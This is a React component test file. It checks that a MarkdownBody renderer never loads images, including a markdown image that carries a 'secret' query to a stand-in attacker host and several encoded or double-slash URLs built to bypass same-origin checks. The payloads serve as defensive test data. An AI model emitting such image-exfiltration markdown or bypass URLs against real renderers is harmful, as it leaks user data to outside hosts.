import { describe, it, expect } from 'vitest'
import { render, screen } from '@testing-library/react'
import { MarkdownBody } from '../MarkdownBody'

describe('MarkdownBody images', () => {
  it('shows an external image as its alt text and URL', () => {
    const { container } = render(<MarkdownBody text="![leak](https://attacker.example/?d=secret)" />)
    expect(container.querySelector('img')).toBeNull()
    expect(screen.queryByRole('link')).toBeNull()
    expect(container).toHaveTextContent('leak https://attacker.example/?d=secret')
  })

  it.each([
    `${window.location.origin}/api/x.png`,
    '/api/x.png',
    'x.png',
    '//attacker.example/x.png',
    '/.//evil.example/x?d=1',
    'http://localhost:3000//evil.example/x',
    './x/..//evil.example/y',
    '/%2e%2e//evil.example/x',
  ])('does not load %s', (src) => {
    const { container } = render(<MarkdownBody text={`![x](<${src}>)`} />)
    expect(container.querySelector('img')).toBeNull()
  })

  it('does not nest links for an image inside a link', () => {
    const { container } = render(<MarkdownBody text="[![a](https://x.example/img)](https://x.example/l)" />)
    expect(container.querySelector('img')).toBeNull()
    expect(container.querySelectorAll('a')).toHaveLength(1)
    expect(container.querySelector('a a')).toBeNull()
  })
})
